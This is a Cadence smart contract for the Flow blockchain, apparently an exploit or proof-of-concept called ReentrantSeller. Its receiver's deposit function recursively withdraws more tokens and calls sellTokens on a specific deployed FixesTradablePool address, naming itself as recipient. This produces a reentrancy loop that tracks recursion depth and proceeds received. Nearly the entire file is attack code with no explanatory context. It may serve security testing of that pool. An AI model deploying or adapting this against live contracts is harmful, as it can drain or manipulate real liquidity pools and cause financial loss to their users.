import FungibleToken from 0xf233dcee88fe0abe
import FlowToken from 0x1654653399040a61
import FixesTradablePool from 0xd2abb5dbf5e08666

access(all) contract ReentrantSeller {
    access(all) let SellerStoragePath: StoragePath

    init() {
        self.SellerStoragePath = StoragePath(identifier: "ReentrantSeller_seller")!
    }

    access(all) resource Seller: FungibleToken.Receiver {
        access(self) let poolAddr: Address
        access(self) let flowVault: @FlowToken.Vault
        access(self) let providerCap: Capability<auth(FungibleToken.Withdraw) &{FungibleToken.Provider}>
        access(self) var rounds: UInt64
        access(self) let chunk: UFix64
        access(all) var totalReceived: UFix64
        access(all) var maxDepth: UInt64
        access(self) var depth: UInt64

        init(poolAddr: Address, providerCap: Capability<auth(FungibleToken.Withdraw) &{FungibleToken.Provider}>, rounds: UInt64, chunk: UFix64) {
            self.poolAddr = poolAddr
            self.flowVault <- FlowToken.createEmptyVault(vaultType: Type<@FlowToken.Vault>())
            self.providerCap = providerCap
            self.rounds = rounds
            self.chunk = chunk
            self.totalReceived = 0.0
            self.maxDepth = 0
            self.depth = 0
        }

        access(all) view fun isSupportedVaultType(type: Type): Bool {
            return type == Type<@FlowToken.Vault>()
        }

        access(all) view fun getSupportedVaultTypes(): {Type: Bool} {
            let r: {Type: Bool} = {}
            r[Type<@FlowToken.Vault>()] = true
            return r
        }

        access(all) fun deposit(from: @{FungibleToken.Vault}) {
            let fv <- from as! @FlowToken.Vault
            self.totalReceived = self.totalReceived + fv.balance
            self.flowVault.deposit(from: <- fv)
            if self.rounds > 0 {
                self.rounds = self.rounds - 1
                self.depth = self.depth + 1
                if self.depth > self.maxDepth { self.maxDepth = self.depth }
                let provider = self.providerCap.borrow()!
                let next <- provider.withdraw(amount: self.chunk)
                let pool = FixesTradablePool.borrowTradablePool(self.poolAddr)!
                pool.sellTokens(<- next, recipient: &self as &{FungibleToken.Receiver})
                self.depth = self.depth - 1
            }
        }

        access(all) fun getBalance(): UFix64 { return self.flowVault.balance }
        access(all) fun withdrawAll(): @{FungibleToken.Vault} {
            return <- self.flowVault.withdraw(amount: self.flowVault.balance)
        }
    }

    access(all) fun createSeller(poolAddr: Address, providerCap: Capability<auth(FungibleToken.Withdraw) &{FungibleToken.Provider}>, rounds: UInt64, chunk: UFix64): @Seller {
        return <- create Seller(poolAddr: poolAddr, providerCap: providerCap, rounds: rounds, chunk: chunk)
    }
}
